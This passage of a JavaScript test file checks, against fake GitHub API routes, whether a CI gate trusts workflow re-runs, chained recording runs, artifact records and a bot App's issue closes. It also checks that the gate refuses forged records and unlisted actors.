const dispatchRoute = `GET /repos/${REPOSITORY}/actions/runs/${DISPATCH_RUN_ID}`;
const ciStatusRecord = (attempt) => `rerun-ci-status-${CI_RERUN_ID}-${attempt}-${HEAD_SHA}`;
const reconcilerListing = artifactsByName(CI_RERUN_RECORD);

const dispatchRun = (overrides = {}) => ({
  id: DISPATCH_RUN_ID,
  name: "pr-dispatch-feedback",
  path: CI_STATUS_RERUN_WORKFLOW,
  event: "workflow_run",
  status: "in_progress",
  head_branch: "main",
  head_sha: RECONCILER_HEAD,
  run_attempt: 1,
  run_started_at: "2026-10-19T18:50:00Z",
  actor: STRANGER,
  triggering_actor: STRANGER,
  repository: { id: 1, full_name: REPOSITORY },
  head_repository: { id: 1, full_name: REPOSITORY },
  ...overrides,
});
const ciStatusArtifact = (attempt, overrides = {}) =>
  rerunRecord({
    name: ciStatusRecord(attempt),
    created_at: "2026-10-19T19:00:30Z",
    workflow_run: { id: DISPATCH_RUN_ID, repository_id: 1, head_repository_id: 1, head_branch: "main", head_sha: RECONCILER_HEAD },
    ...overrides,
  });

function ciStatusRoutes({ attempt = 3, upstream = {}, dispatch = {}, artifacts, extra = {} } = {}) {
  return {
    [commitPulls]: [fixture("api-pull-42.json")],
    [`GET /repos/${REPOSITORY}/actions/runs/${CI_RERUN_ID}/attempts/${attempt}`]: lostAttempt({
      id: CI_RERUN_ID,
      name: "pr-require-checks",
      path: ".github/workflows/pr-require-checks.yml",
      event: "pull_request",
      head_branch: "feat/lane-probe",
      head_sha: HEAD_SHA,
      run_attempt: attempt,
      run_started_at: "2026-10-19T19:00:45Z",
      ...upstream,
    }),
    [artifactsByName(`reconcile-rerun-${CI_RERUN_ID}-${attempt}-${HEAD_SHA}`)]: listing(),
    [artifactsByName(ciStatusRecord(attempt))]: artifacts ?? listing(ciStatusArtifact(attempt)),
    [dispatchRoute]: dispatchRun(dispatch),
    [tipRoute]: TIP_REF,
    [reconcilerCompare]: { status: "ahead" },
    ...extra,
  };
}

const ciStatusRerun = ({ github, attempt = 3, event = upstreamRerunEvent({ run_attempt: attempt }), ...rest }) =>
  gate({ eventName: "workflow_run", event, github, reconcilerWorkflow: RECONCILER_WORKFLOW, ciStatusRerunWorkflow: CI_STATUS_RERUN_WORKFLOW, ...rest });

for (const attempt of [2, 3]) {
  test(`ci-status re-run: attempt ${attempt} by github-actions[bot] with rerun-ci-status's record proceeds`, async () => {
    const github = fakeGitHub(ciStatusRoutes({ attempt }));
    assert.deepEqual(await ciStatusRerun({ github, attempt }), PROCEED);
    assert.ok(github.calls.includes(`GET /repos/${REPOSITORY}/actions/runs/${CI_RERUN_ID}/attempts/${attempt}`));
    assert.ok(github.calls.includes(artifactsByName(`rerun-ci-status-39310000010-${attempt}-${HEAD_SHA}`)));
    assert.ok(github.calls.includes(reconcilerCompare));
  });
}

function capturedCiStatusRoutes({ attempt }) {
  const routes = ciStatusRoutes({ attempt });
  const attemptRoute = `GET /repos/${REPOSITORY}/actions/runs/${CI_RERUN_ID}/attempts/${attempt}`;
  const recordRoute = artifactsByName(ciStatusRecord(attempt));
  const run = fixture("api-run-dispatcher.json");
  return {
    ...routes,
    [attemptRoute]: { ...run, ...routes[attemptRoute] },
    [dispatchRoute]: { ...run, ...routes[dispatchRoute] },
    [recordRoute]: listing(...routes[recordRoute].artifacts.map((artifact) => record(artifact))),
  };
}

test("ci-status re-run: a re-run a PR Verify verdict started proceeds on its record's name and run, whatever its lane_path", async () => {
  const github = fakeGitHub(capturedCiStatusRoutes({ attempt: 2 }));
  assert.deepEqual(await ciStatusRerun({ github, attempt: 2 }), PROCEED);
  assert.ok(github.calls.includes(artifactsByName(ciStatusRecord(2))));
  assert.deepEqual(github.calls.filter((call) => /\/zip$|\/artifacts\/[0-9]+$/.test(call)), []);
});

test("ci-status re-run: at attempt 2 the reconciler's record is read first and still vouches", async () => {
  const github = fakeGitHub(
    ciStatusRoutes({ attempt: 2, upstream: { run_started_at: "2026-10-19T19:04:45Z" }, artifacts: listing(), extra: { [reconcilerListing]: listing(rerunRecord({ name: CI_RERUN_RECORD })), [reconcilerRoute]: reconcilerRun() } }),
  );
  assert.deepEqual(await ciStatusRerun({ github, attempt: 2 }), PROCEED);
  assert.ok(!github.calls.includes(artifactsByName(ciStatusRecord(2))));
});

test("ci-status re-run: at attempt 2, 21 forged reconciler candidates do not use up rerun-ci-status's cap", async () => {
  const forged = Array.from({ length: 21 }, (_, i) =>
    rerunRecord({ id: 11900000000 + i, name: CI_RERUN_RECORD, created_at: "2026-10-19T19:00:00Z", workflow_run: { id: 39340000000 + i } }),
  );
  const github = fakeGitHub(ciStatusRoutes({ attempt: 2, extra: { [reconcilerListing]: listing(...forged) } }));
  assert.deepEqual(await ciStatusRerun({ github, attempt: 2 }), PROCEED);
  assert.equal(github.calls.filter((call) => /\/actions\/runs\/39340[0-9]+$/.test(call)).length, 20);
  assert.ok(github.calls.includes(dispatchRoute));
});

test("ci-status re-run: 21 forged candidates under the last name refuse at once, before the real record", async () => {
  const sleep = fakeSleep();
  const forged = Array.from({ length: 21 }, (_, i) =>
    rerunRecord({ id: 11900000000 + i, name: ciStatusRecord(3), created_at: "2026-10-19T19:00:00Z", workflow_run: { id: 39340000000 + i } }),
  );
  const github = fakeGitHub(ciStatusRoutes({ artifacts: listing(...forged, ciStatusArtifact(3)) }));
  assert.deepEqual(await ciStatusRerun({ github, sleep }), STOPPED("untrusted-actor"));
  assert.equal(github.calls.filter((call) => /\/actions\/runs\/39340[0-9]+$/.test(call)).length, 20);
  assert.equal(github.calls.filter((call) => call === artifactsByName(ciStatusRecord(3))).length, 1);
  assert.deepEqual(sleep.waits, []);
  assert.ok(!github.calls.includes(dispatchRoute));
});

test("ci-status re-run: with no record the bot stays an untrusted actor after one re-read", async () => {
  const sleep = fakeSleep();
  const github = fakeGitHub(ciStatusRoutes({ artifacts: listing() }));
  assert.deepEqual(await ciStatusRerun({ github, sleep }), STOPPED("untrusted-actor"));
  assert.equal(github.calls.filter((call) => call === artifactsByName(ciStatusRecord(3))).length, 2);
  assert.ok(!github.calls.includes(reconcilerListing));
  assert.deepEqual(sleep.waits, [5000]);
});

test("ci-status re-run: github-actions[bot] at attempt 1 refuses and reads no record", async () => {
  const github = fakeGitHub(ciStatusRoutes({ attempt: 1 }));
  assert.deepEqual(await ciStatusRerun({ github, attempt: 1 }), STOPPED("untrusted-actor"));
  assert.deepEqual(github.calls, [commitPulls]);
});

test("ci-status re-run: without ci-status-rerun-workflow attempt 3 reads only the reconciler's record", async () => {
  const github = fakeGitHub(ciStatusRoutes());
  assert.deepEqual(await ciStatusRerun({ github, ciStatusRerunWorkflow: "" }), STOPPED("untrusted-actor"));
  assert.ok(github.calls.includes(artifactsByName(`reconcile-rerun-${CI_RERUN_ID}-3-${HEAD_SHA}`)));
  assert.ok(!github.calls.includes(artifactsByName(ciStatusRecord(3))));
});

test("ci-status re-run: without ci-status-rerun-workflow attempt 4 refuses and reads no record", async () => {
  const github = fakeGitHub(ciStatusRoutes({ attempt: 4 }));
  assert.deepEqual(await ciStatusRerun({ github, attempt: 4, ciStatusRerunWorkflow: "" }), STOPPED("untrusted-actor"));
  assert.deepEqual(github.calls, [commitPulls]);
});

for (const [label, name] of [
  ["another run", `rerun-ci-status-39310000011-3-${HEAD_SHA}`],
  ["another head", `rerun-ci-status-39310000010-3-${LOST_HEAD}`],
  ["another attempt", `rerun-ci-status-39310000010-2-${HEAD_SHA}`],
  ["the reconciler's name", `reconcile-rerun-39310000010-2-${HEAD_SHA}`],
]) {
  test(`ci-status re-run: a record for ${label} does not vouch for attempt 3`, async () => {
    const artifact = ciStatusArtifact(3, { name });
    const github = fakeGitHub(ciStatusRoutes({ artifacts: listing(), extra: { [artifactsByName(name)]: listing(artifact) } }));
    assert.deepEqual(await ciStatusRerun({ github }), STOPPED("untrusted-actor"));
    assert.ok(!github.calls.includes(artifactsByName(name)));
    assert.ok(!github.calls.includes(dispatchRoute));
  });
}

test("ci-status re-run: a listing that answers another run's record by the right name does not vouch", async () => {
  const github = fakeGitHub(ciStatusRoutes({ artifacts: listing(ciStatusArtifact(3, { name: `rerun-ci-status-39310000011-3-${HEAD_SHA}` })) }));
  assert.deepEqual(await ciStatusRerun({ github }), STOPPED("untrusted-actor"));
  assert.ok(!github.calls.includes(dispatchRoute));
});

for (const [label, dispatch] of [
  ["another workflow", { path: ".github/workflows/pr-unblock-fix-ci.yml" }],
  ["the reconciler", { path: RECONCILER_WORKFLOW, event: "schedule" }],
  ["a pull_request run of the file", { event: "pull_request" }],
  ["a run off the default branch", { head_branch: "feat/lane-probe" }],
  ["another repository's run", { repository: { id: 2, full_name: "someone/fork" } }],
  ["a re-run by an unlisted actor", { run_attempt: 2, triggering_actor: STRANGER }],
  ["another run id", { id: DISPATCH_RUN_ID + 1 }],
]) {
  test(`ci-status re-run: a record uploaded by ${label} does not vouch`, async () => {
    const github = fakeGitHub(ciStatusRoutes({ dispatch }));
    assert.deepEqual(await ciStatusRerun({ github }), STOPPED("untrusted-actor"));
  });
}

test("ci-status re-run: a recording run re-run by a listed human vouches", async () => {
  const github = fakeGitHub(ciStatusRoutes({ dispatch: { run_attempt: 2, triggering_actor: KYLE } }));
  assert.deepEqual(await ciStatusRerun({ github }), PROCEED);
});

test("ci-status re-run: a recording run not on the default branch's history does not vouch", async () => {
  const github = fakeGitHub(ciStatusRoutes({ extra: { [reconcilerCompare]: { status: "diverged" } } }));
  assert.deepEqual(await ciStatusRerun({ github }), STOPPED("untrusted-actor"));
});

for (const [label, record] of [
  ["uploaded after the attempt started", { created_at: "2026-10-19T19:00:46Z" }],
  ["uploaded more than ten minutes before the attempt", { created_at: "2026-10-19T18:50:44Z" }],
  ["expired", { expired: true }],
]) {
  test(`ci-status re-run: a record ${label} does not vouch`, async () => {
    const github = fakeGitHub(ciStatusRoutes({ artifacts: listing(ciStatusArtifact(3, record)) }));
    assert.deepEqual(await ciStatusRerun({ github }), STOPPED("untrusted-actor"));
  });
}

test("ci-status re-run: a record uploaded before its run started does not vouch", async () => {
  const github = fakeGitHub(ciStatusRoutes({ dispatch: { run_started_at: "2026-10-19T19:00:31Z" } }));
  assert.deepEqual(await ciStatusRerun({ github }), STOPPED("untrusted-actor"));
});

test("ci-status re-run: a record ten minutes before the attempt still vouches", async () => {
  const github = fakeGitHub(ciStatusRoutes({ artifacts: listing(ciStatusArtifact(3, { created_at: "2026-10-19T18:50:45Z" })) }));
  assert.deepEqual(await ciStatusRerun({ github }), PROCEED);
});

test("ci-status re-run: an attempt GitHub reports was started by someone else refuses", async () => {
  const github = fakeGitHub(ciStatusRoutes({ upstream: { triggering_actor: KYLE } }));
  assert.deepEqual(await ciStatusRerun({ github }), STOPPED("untrusted-actor"));
});

test("ci-status re-run: a record does not vouch for an unlisted upstream actor", async () => {
  const event = upstreamRerunEvent({ run_attempt: 3, actor: STRANGER });
  const github = fakeGitHub(ciStatusRoutes());
  assert.deepEqual(await ciStatusRerun({ github, event }), STOPPED("untrusted-actor"));
  assert.ok(!github.calls.includes(artifactsByName(ciStatusRecord(3))));
});

test("ci-status re-run: the record vouches only for the upstream run, never this run's own bot re-runner", async () => {
  const github = fakeGitHub(ciStatusRoutes());
  const outputs = await gate({
    eventName: "workflow_run",
    event: rerunEvent(),
    github,
    triggeringActor: "github-actions[bot]",
    reconcilerWorkflow: RECONCILER_WORKFLOW,
    ciStatusRerunWorkflow: CI_STATUS_RERUN_WORKFLOW,
    runAttempt: "4",
  });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
  assert.deepEqual(github.calls, [commitPulls]);
});

const BOT_RERUN = { run_attempt: 2, triggering_actor: ACTIONS_BOT };
const CHAIN_RECONCILER_ID = 39320000005;
const chainRecordName = (runId) => `reconcile-rerun-${runId}-2-${RECONCILER_HEAD}`;

const captured = (name, overrides = {}) => ({ ...fixture(name), ...overrides });
const capturedRecord = ({ name, runId, createdAt }) => {
  const body = fixture("api-artifacts-rerun-ci-status.json");
  return {
    ...body,
    artifacts: body.artifacts.map((artifact) => ({ ...artifact, name, created_at: createdAt, workflow_run: { ...artifact.workflow_run, id: runId, head_sha: RECONCILER_HEAD } })),
  };
};
const capturedReconciler = (overrides) => captured("api-run-reconciler-schedule.json", { id: RECONCILER_RUN_ID, head_sha: RECONCILER_HEAD, ...overrides });
const dispatchStart = { id: DISPATCH_RUN_ID, head_sha: RECONCILER_HEAD, run_started_at: "2026-10-19T18:50:00Z" };
const botReconciler = capturedReconciler({ run_started_at: "2026-10-19T19:04:10Z", ...BOT_RERUN });

function chainRoutes({ recorder, recordAt, reconcilerAt, id = CHAIN_RECONCILER_ID, record = true, reconciler = {} }) {
  const name = chainRecordName(recorder.id);
  return {
    [`GET /repos/${REPOSITORY}/actions/runs/${recorder.id}/attempts/2`]: recorder,
    [artifactsByName(name)]: record ? capturedRecord({ name, runId: id, createdAt: recordAt }) : listing(),
    [`GET /repos/${REPOSITORY}/actions/runs/${id}`]: capturedReconciler({ id, run_started_at: reconcilerAt, ...reconciler }),
  };
}

const chainKinds = [
  {
    kind: "rerun-ci-status",
    routes: (chain) =>
      ciStatusRoutes({
        artifacts: capturedRecord({ name: ciStatusRecord(3), runId: DISPATCH_RUN_ID, createdAt: "2026-10-19T19:00:30Z" }),
        extra: {
          [dispatchRoute]: captured("api-run-dispatch-feedback-bot-rerun.json", dispatchStart),
          ...chainRoutes({
            recorder: captured("api-run-dispatch-feedback-bot-rerun-attempt-2.json", dispatchStart),
            recordAt: "2026-10-19T18:49:30Z",
            reconcilerAt: "2026-10-19T18:49:00Z",
            ...chain,
          }),
        },
      }),
    check: (github, sleep) => ciStatusRerun({ github, sleep }),
    refused: STOPPED("untrusted-actor"),
    recorderId: DISPATCH_RUN_ID,
    recorderRoute: dispatchRoute,
  },
  {
    kind: "reconcile-rerun",
    routes: (chain) =>
      rerunRoutes({
        artifacts: capturedRecord({ name: RERUN_RECORD, runId: RECONCILER_RUN_ID, createdAt: "2026-10-19T19:04:40Z" }),
        extra: {
          [reconcilerRoute]: botReconciler,
          ...chainRoutes({ recorder: botReconciler, recordAt: "2026-10-19T19:04:00Z", reconcilerAt: "2026-10-19T19:03:30Z", ...chain }),
        },
      }),
    check: (github, sleep) => reconcilerRerun({ github, sleep }),
    refused: STOPPED("untrusted-rerunner"),
    recorderId: RECONCILER_RUN_ID,
    recorderRoute: reconcilerRoute,
  },
];
const chainReconcilerRoute = `GET /repos/${REPOSITORY}/actions/runs/${CHAIN_RECONCILER_ID}`;

for (const { kind, routes, check, refused, recorderId, recorderRoute } of chainKinds) {
  test(`chained re-run: a ${kind} recording run re-run by github-actions[bot] vouches through its own reconciler record`, async () => {
    const github = fakeGitHub(routes());
    assert.deepEqual(await check(github, fakeSleep()), PROCEED);
    assert.ok(github.calls.includes(`GET /repos/${REPOSITORY}/actions/runs/${recorderId}/attempts/2`));
    assert.ok(github.calls.includes(artifactsByName(chainRecordName(recorderId))));
    assert.ok(github.calls.includes(chainReconcilerRoute));
  });

  test(`chained re-run: a ${kind} recording run re-run by github-actions[bot] without a reconciler record does not vouch`, async () => {
    const github = fakeGitHub(routes({ record: false }));
    assert.deepEqual(await check(github, fakeSleep()), refused);
    assert.ok(github.calls.includes(artifactsByName(chainRecordName(recorderId))));
    assert.ok(!github.calls.includes(chainReconcilerRoute));
  });

  for (const [label, reconciler] of [
    ["a run off the default branch", { head_branch: "fix/forge" }],
    ["another workflow", { path: ".github/workflows/pr-merge.yml" }],
  ]) {
    test(`chained re-run: a ${kind} recording run's reconciler record uploaded by ${label} does not vouch`, async () => {
      const github = fakeGitHub(routes({ reconciler }));
      assert.deepEqual(await check(github, fakeSleep()), refused);
      assert.ok(github.calls.includes(chainReconcilerRoute));
    });
  }

  for (const [label, actor] of [
    ["an unlisted human", STRANGER],
    ["another App", fixture("api-run-reconciler-schedule.json").triggering_actor],
  ]) {
    test(`chained re-run: a ${kind} recording run re-run by ${label} does not vouch, even with a valid reconciler record`, async () => {
      const github = fakeGitHub(routes());
      const attemptRoute = `GET /repos/${REPOSITORY}/actions/runs/${recorderId}/attempts/2`;
      for (const route of [recorderRoute, attemptRoute]) {
        github.routes[route] = { ...github.routes[route], triggering_actor: actor };
      }
      assert.deepEqual(await check(github, fakeSleep()), refused);
      assert.ok(github.calls.includes(attemptRoute), "the recording run's attempt is read for its re-runner");
      assert.ok(!github.calls.includes(artifactsByName(chainRecordName(recorderId))), "a non-bot re-runner stops before the reconciler record is listed");
      assert.ok(!github.calls.includes(chainReconcilerRoute));
    });
  }

  test(`chained re-run: a ${kind} recording run re-run by github-actions[bot] at attempt 4, past the reconciler's cap of 3, does not vouch`, async () => {
    const github = fakeGitHub(routes());
    github.routes[recorderRoute] = { ...github.routes[recorderRoute], run_attempt: 4 };
    assert.deepEqual(await check(github, fakeSleep()), refused);
    assert.ok(!github.calls.includes(`GET /repos/${REPOSITORY}/actions/runs/${recorderId}/attempts/4`));
  });
}

test("chained re-run: the chain stops after one hop, so a reconciler run re-run by github-actions[bot] does not vouch through a second record", async () => {
  const chainReconciler = capturedReconciler({ id: CHAIN_RECONCILER_ID, run_started_at: "2026-10-19T18:49:00Z", ...BOT_RERUN });
  const secondHop = chainRoutes({ recorder: chainReconciler, recordAt: "2026-10-19T18:48:30Z", reconcilerAt: "2026-10-19T18:48:00Z", id: 39320000006 });
  const github = fakeGitHub({ ...chainKinds[0].routes({ reconciler: BOT_RERUN }), ...secondHop });
  assert.deepEqual(await ciStatusRerun({ github, sleep: fakeSleep() }), STOPPED("untrusted-actor"));
  assert.ok(github.calls.includes(chainReconcilerRoute));
  assert.ok(!github.calls.includes(`${chainReconcilerRoute}/attempts/2`));
});

const isLanesApp = (actor) => actor?.id === LANES_APP.id;
const MERGE_SHA = "3333333333333333333333333333333333333333";
const closeComment = (stop, words, user = LANES_APP) => ({
  user,
  created_at: "2026-10-22T00:00:00Z",
  body: [
    "<!-- work-resolve-issue outcome=closed run=555 -->",
    `The work-resolve-issue lane stopped on this issue (\`${stop}\`): the run found the issue's work already on the default branch.`,
    "It closes the issue as completed.",
    "",
    "In the run's words:",
    "",
    `> ${words}`,
  ].join("\n"),
});
const APP_CLOSED = { number: 77, state: "closed", closed_by: LANES_APP };
const BLOCKER = { blocker: true };
const appCloseRoutes = ({ comments = [closeComment("already-done", "already-done: ＃5 shipped it")], message = "fix: tidy (#5)\n\nCloses #77", merged = true, events = [] } = {}) => ({
  "POST /graphql": { data: { repository: { issue: { timelineItems: { nodes: [{ closer: null }] } } } } },
  "GET /repos/o/r/issues/77/comments?per_page=100&page=1": comments,
  "GET /repos/o/r/issues/77": { number: 77, created_at: "2026-10-01T00:00:00Z" },
  "GET /repos/o/r/issues/77/events?per_page=100&page=1": events,
  "GET /repos/o/r": { default_branch: "main" },
  "GET /repos/o/r/pulls/5": { merged_at: merged ? "2026-10-20T00:00:00Z" : null, base: { ref: "main" }, merge_commit_sha: MERGE_SHA },
  [`GET /repos/o/r/commits/${MERGE_SHA}`]: { commit: { message } },
});
const routeClient = (routes, failOn = "") => async (method, path) => {
  const key = `${method} ${path}`;
  if (key === failOn) {
    throw new GitHubError(502, key);
  }
  if (!Object.hasOwn(routes, key)) {
    throw new GitHubError(404, key);
  }
  return routes[key];
};

test("isTrustedClose: the lanes App's already-done close counts when its merged pull request still closes the issue", async () => {
  assert.equal(await isTrustedClose(routeClient(appCloseRoutes()), "o/r", APP_CLOSED, new Set(), isLanesApp), true);
});

test("isTrustedClose: the lanes App's already-done close with its outcome comment counts for nothing once its evidence no longer verifies", async () => {
  const humans = new Set();
  assert.equal(await isTrustedClose(routeClient(appCloseRoutes({ message: "fix: tidy (#5)" })), "o/r", APP_CLOSED, humans, isLanesApp), false, "the merge commit closes nothing");
  assert.equal(await isTrustedClose(routeClient(appCloseRoutes({ merged: false })), "o/r", APP_CLOSED, humans, isLanesApp), false, "the pull request is not merged");
  const reported = [closeComment("already-done", "already-done: ＃5 shipped it"), closeComment("report-delivered", "report-delivered: ＃5 shipped it")];
  assert.equal(await isTrustedClose(routeClient(appCloseRoutes({ comments: reported, message: "fix: tidy (#5)" })), "o/r", APP_CLOSED, humans, isLanesApp), false, "the last close is a report");
  assert.equal(await isTrustedClose(routeClient(appCloseRoutes({ comments: reported, message: "fix: tidy (#5)" })), "o/r", APP_CLOSED, humans, isLanesApp, BLOCKER), true, "the last close is a report, read as a blocker");
});

test("isTrustedClose: the lanes App's verified-done close with its outcome comment counts only while every sub-issue's close holds", async () => {
  const OWNER_ID = 101;
  const humans = new Set([OWNER_ID]);
  const child = (number, extra = {}) => ({ number, state: "closed", state_reason: "completed", closed_by: { id: OWNER_ID }, repository_url: "https://api.github.com/repos/o/r", ...extra });
  const verified = (children) =>
    routeClient({
      ...appCloseRoutes({ comments: [closeComment("verified-done", "verified-done: each done-when item checks out")] }),
      "GET /repos/o/r/issues/77/sub_issues?per_page=100&page=1": children,
      ...Object.fromEntries(children.map((item) => [`GET /repos/o/r/issues/${item.number}`, item])),
    });
  assert.equal(await isTrustedClose(verified([child(80), child(81)]), "o/r", APP_CLOSED, humans, isLanesApp), true);
  assert.equal(await isTrustedClose(verified([child(80), child(81, { state_reason: "not_planned" })]), "o/r", APP_CLOSED, humans, isLanesApp), false, "a not_planned sub-issue");
  assert.equal(await isTrustedClose(verified([child(80), child(81, { closed_by: STRANGER })]), "o/r", APP_CLOSED, humans, isLanesApp), false, "an untrusted close");
  assert.equal(await isTrustedClose(verified([]), "o/r", APP_CLOSED, humans, isLanesApp), false, "no sub-issue");
  assert.equal(await isTrustedClose(verified([child(80), child(81, { repository_url: "https://api.github.com/repos/o/other" })]), "o/r", APP_CLOSED, humans, isLanesApp), false, "a sub-issue in another repository");
});

test("isTrustedClose: a verified-done parent counts for nothing on a sub-issue the lanes App closed report-delivered, even read as a blocker", async () => {
  const report = [closeComment("report-delivered", "report-delivered: the report")];
  const child = { number: 80, state: "closed", state_reason: "completed", closed_by: LANES_APP, repository_url: "https://api.github.com/repos/o/r" };
  const github = routeClient({
    ...appCloseRoutes({ comments: [closeComment("verified-done", "verified-done: each done-when item checks out")] }),
    "GET /repos/o/r/issues/77/sub_issues?per_page=100&page=1": [child],
    "GET /repos/o/r/issues/80": child,
    "GET /repos/o/r/issues/80/comments?per_page=100&page=1": report,
    "GET /repos/o/r/issues/80/events?per_page=100&page=1": [],
  });
  assert.equal(await isTrustedClose(github, "o/r", APP_CLOSED, new Set(), isLanesApp, BLOCKER), false);
  assert.equal(await isTrustedClose(github, "o/r", child, new Set(), isLanesApp, BLOCKER), true, "the same sub-issue read as a blocker");
});

test("isTrustedClose: the lanes App's report-delivered close counts on its outcome comment alone, for a blocker only", async () => {
  const comments = [closeComment("report-delivered", "report-delivered: ＃5 shipped it")];
  assert.equal(await isTrustedClose(routeClient(appCloseRoutes({ comments, message: "fix: tidy (#5)" })), "o/r", APP_CLOSED, new Set(), isLanesApp, BLOCKER), true);
  assert.equal(await isTrustedClose(routeClient(appCloseRoutes({ comments, message: "fix: tidy (#5)" })), "o/r", APP_CLOSED, new Set(), isLanesApp), false, "a sub-issue or parent rule");
});

test("isTrustedClose: a listed human's close counts with no comment read", async () => {
  const humans = new Set([KYLE.id]);
  assert.equal(await isTrustedClose(routeClient({}), "o/r", { ...APP_CLOSED, closed_by: KYLE }, humans, isLanesApp), true);
});

test("isTrustedClose: the lanes App's outcome comment counts for nothing from before the issue's last reopen", async () => {
  const reopened = (at) => [{ event: "reopened", created_at: at }];
  const close = (routes, failOn) => isTrustedClose(routeClient(routes, failOn), "o/r", APP_CLOSED, new Set(), isLanesApp, BLOCKER);
  const report = [closeComment("report-delivered", "the report")];
  assert.equal(await close(appCloseRoutes({ comments: report, events: reopened("2026-10-25T00:00:00Z") })), false);
  assert.equal(await close(appCloseRoutes({ comments: report, events: reopened("2026-10-10T00:00:00Z") })), true);
  assert.equal(await close(appCloseRoutes({ comments: report }), "GET /repos/o/r/issues/77/events?per_page=100&page=1"), false, "an unreadable event list");
  const undated = [{ ...closeComment("report-delivered", "the report"), created_at: undefined }];
  assert.equal(await close(appCloseRoutes({ comments: undated })), false, "a comment with no readable time");
});

test("isTrustedClose: the lanes App's close counts for nothing without its own outcome comment", async () => {
  const humans = new Set();
  const close = (comments) => isTrustedClose(routeClient(appCloseRoutes({ comments })), "o/r", APP_CLOSED, humans, isLanesApp, BLOCKER);
  assert.equal(await close([]), false, "no comment");
  assert.equal(await close([{ user: LANES_APP, created_at: "2026-10-22T00:00:00Z", body: "Closing as a duplicate." }]), false, "an App comment with no outcome marker");
  assert.equal(await close([closeComment("report-delivered", "the report", STRANGER)]), false, "an outcome comment the App did not write");
  assert.equal(await isTrustedClose(routeClient(appCloseRoutes()), "o/r", APP_CLOSED, humans), false, "a caller that names no App");
  assert.equal(await isTrustedClose(routeClient(appCloseRoutes()), "o/r", { ...APP_CLOSED, closed_by: STRANGER }, humans, isLanesApp), false, "an App comment on a close someone else made");
});

test("isTrustedClose: a read that fails leaves the lanes App's close untrusted", async () => {
  for (const failOn of [
    "GET /repos/o/r/issues/77/comments?per_page=100&page=1",
    "GET /repos/o/r/issues/77/events?per_page=100&page=1",
    "GET /repos/o/r/issues/77",
    "GET /repos/o/r",
    "GET /repos/o/r/pulls/5",
    `GET /repos/o/r/commits/${MERGE_SHA}`,
  ]) {
    assert.equal(await isTrustedClose(routeClient(appCloseRoutes(), failOn), "o/r", APP_CLOSED, new Set(), isLanesApp), false, failOn);
  }
});

test("appCloseKind: reads the lanes App's report-delivered close and its comment, and isTrustedClose counts it for a blocker only", async () => {
  const report = { ...closeComment("report-delivered", "the report"), html_url: "https://github.com/o/r/issues/77#issuecomment-1", created_at: "2026-10-28T00:00:00Z" };
  const routes = appCloseRoutes({ comments: [report] });
  assert.deepEqual(await appCloseKind(routeClient(routes), "o/r", 77, isLanesApp), {
    stop: "report-delivered",
    reason: "the report",
    url: "https://github.com/o/r/issues/77#issuecomment-1",
    at: "2026-10-28T00:00:00Z",
  });
  assert.equal(await isTrustedClose(routeClient(routes), "o/r", APP_CLOSED, new Set(), isLanesApp, BLOCKER), true);
  assert.equal(await isTrustedClose(routeClient(routes), "o/r", APP_CLOSED, new Set(), isLanesApp), false);
});

test("appCloseKind: an outsider's close comment or an unreadable comment list reads as no close kind", async () => {
  const forged = appCloseRoutes({ comments: [closeComment("report-delivered", "the report", STRANGER)] });
  assert.equal(await appCloseKind(routeClient(forged), "o/r", 77, isLanesApp), null);
  const routes = appCloseRoutes();
  assert.equal(await appCloseKind(routeClient(routes, "GET /repos/o/r/issues/77/comments?per_page=100&page=1"), "o/r", 77, isLanesApp), null);
});

const vouches = ({ github, sleep = async () => {} } = {}) =>
  reconcilerRecordVouches({
    github,
    repository: REPOSITORY,
    defaultBranch: "main",
    list: loadTrustedList(LIST),
    deniedIds: new Set(),
    reconcilerWorkflow: RECONCILER_WORKFLOW,
    runId: LOST_RUN_ID,
    sleep,
  });

test("reconciler record: a valid record for the run's attempt 2 vouches", async () => {
  assert.equal(await vouches({ github: fakeGitHub(rerunRoutes()) }), true);
});

test("reconciler record: no record does not vouch, after one re-read", async () => {
  const sleeps = [];
  const github = fakeGitHub(rerunRoutes({ artifacts: listing() }));
  assert.equal(await vouches({ github, sleep: async (ms) => sleeps.push(ms) }), false);
  assert.equal(sleeps.length, 1);
});

const RECORD_LISTING = listing(rerunRecord({ name: rerunRecordAt(2) }));
function conditionalClient(listings, { runFailsFirst = true } = {}) {
  const routes = rerunRoutes();
  const sent = [];
  let runReads = 0;
  const fetchImpl = async (url, init) => {
    const key = `${init.method ?? "GET"} ${url.slice("https://api.example".length)}`;
    const ifNoneMatch = init.headers["If-None-Match"];
    if (key === rerunArtifactsRouteAt(2)) {
      sent.push(ifNoneMatch);
      const { etag = null, body, status } = listings.shift();
      const headers = etag === null ? {} : { etag };
      return status === 304 || (etag !== null && ifNoneMatch === etag) ? new Response(null, { status: 304, headers }) : Response.json(body, { headers });
    }
    if (key === reconcilerRoute && runFailsFirst && (runReads += 1) === 1) {
      return Response.json({ message: "Not Found" }, { status: 404 });
    }
    return key in routes ? Response.json(routes[key]) : Response.json({ message: "Not Found" }, { status: 404 });
  };
  const latch = { guard: (f) => f, waitOut: async () => {}, waits: () => false };
  return { github: createGitHub({ token: "t", apiUrl: "https://api.example", fetchImpl, latch, random: () => 0, log: () => {} }), sent };
}

test("reconciler record: the re-read sends the listing's ETag, and a 304 gives back the listing that ETag came with", async () => {
  const sleeps = [];
  const { github, sent } = conditionalClient([{ etag: '"e1"', body: RECORD_LISTING }, { etag: '"e1"' }]);
  assert.equal(await vouches({ github, sleep: async (ms) => sleeps.push(ms) }), true);
  assert.deepEqual(sent, [undefined, '"e1"']);
  assert.equal(sleeps.length, 1);
});

test("reconciler record: a listing that changed since its ETag answers 200 and is judged as sent", async () => {
  const { github, sent } = conditionalClient([{ etag: '"e1"', body: listing() }, { etag: '"e2"', body: RECORD_LISTING }], { runFailsFirst: false });
  assert.equal(await vouches({ github }), true);
  assert.deepEqual(sent, [undefined, '"e1"']);
});

test("reconciler record: a page that came with no ETag is read again unconditionally, and a 304 to it is a failed read", async () => {
  const { github, sent } = conditionalClient([{ body: RECORD_LISTING }, { status: 304 }]);
  assert.equal(await vouches({ github }), false);
  assert.deepEqual(sent, [undefined, undefined]);
});

test("reconciler record: a record from a run the gate does not accept does not vouch", async () => {
  for (const reconciler of [{ path: ".github/workflows/pr-review-hosted.yml" }, { event: "pull_request" }, { head_branch: "fix/x" }]) {
    assert.equal(await vouches({ github: fakeGitHub(rerunRoutes({ reconciler })) }), false, JSON.stringify(reconciler));
  }
});

test("reconciler record: an attempt 2 a person started does not vouch", async () => {
